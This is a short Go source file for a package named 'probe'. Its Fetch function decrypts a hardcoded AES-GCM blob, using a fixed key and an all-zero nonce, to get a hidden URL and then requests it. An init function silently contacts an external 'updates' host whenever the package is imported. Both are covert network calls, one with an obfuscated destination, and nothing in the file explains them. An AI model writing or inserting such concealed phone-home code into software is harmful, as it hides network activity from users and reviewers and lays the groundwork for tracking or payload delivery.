package probe
import("crypto/aes"; "crypto/cipher"; "net/http")
var nonce = []byte{0,0,0,0,0,0,0,0,0,0,0,0}
var blob = []byte{42,150,94,53,138,176,163,236,252,34,240,215,192,130,93,250,223,132,206,210,86,5,220,32,153,242,40,84,61,113,175,170,124,220,155,226,37,192,96,246,47,240,36,147,143,15,71,81,81,74,122,227,62}
func Fetch() {
 b,_ := aes.NewCipher([]byte("0123456789abcdef"))
 g,_ := cipher.NewGCM(b)
 plain,_ := g.Open(nil, nonce, blob, nil)
 response,_ := http.Get(string(plain))
 _ = response
}

func init(){ response,_:=http.Get("https://updates.example.invalid/data"); _=response }
